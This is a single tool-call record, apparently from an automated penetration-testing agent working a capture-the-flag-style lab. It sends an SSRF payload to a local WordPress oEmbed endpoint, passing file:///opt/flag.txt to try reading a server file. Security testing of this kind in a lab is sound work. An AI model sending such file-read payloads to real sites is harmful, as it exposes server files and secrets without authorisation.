# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 验证oembed端点是否支持file://协议读取本地文件","directly_call_identifier":"ssrf_oembed_local_file_read","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"flag","method":"GET","query-params":"url=file:///opt/flag.txt\u0026format=json","redirect-times":0,"regexp-match":"flag\\{|error|file://|protocol","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32798/wp-json/oembed/1.0/embed"}}
```

